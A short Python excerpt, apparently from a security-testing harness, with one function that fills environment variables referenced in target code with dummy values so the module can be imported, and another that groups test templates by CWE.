def discover_env_vars(root: Path | str) -> dict[str, str]:
    """Find env vars the target dereferences, so importing it does not raise KeyError.

    Values are obvious dummies: the point is to get the module importable, not to
    reproduce a real deployment.
    """
    from pathlib import Path

    found: dict[str, str] = {}
    base = Path(root)
    files = [base] if base.is_file() else sorted(base.rglob("*.py"))[:400]
    for p in files:
        try:
            text = p.read_text(errors="replace")
        except OSError:
            continue
        for m in _ENV_RE.finditer(text):
            name = m.group(1) or m.group(2)
            if name:
                found.setdefault(name, f"spectre-dummy-{name.lower()}")
        if len(found) > 60:
            break
    return found


def templates_by_cwe() -> dict[str, list[str]]:
    out: dict[str, list[str]] = {}
    for t in TEMPLATES:
        out.setdefault(t.cwe, []).append(t.technique)
    return out
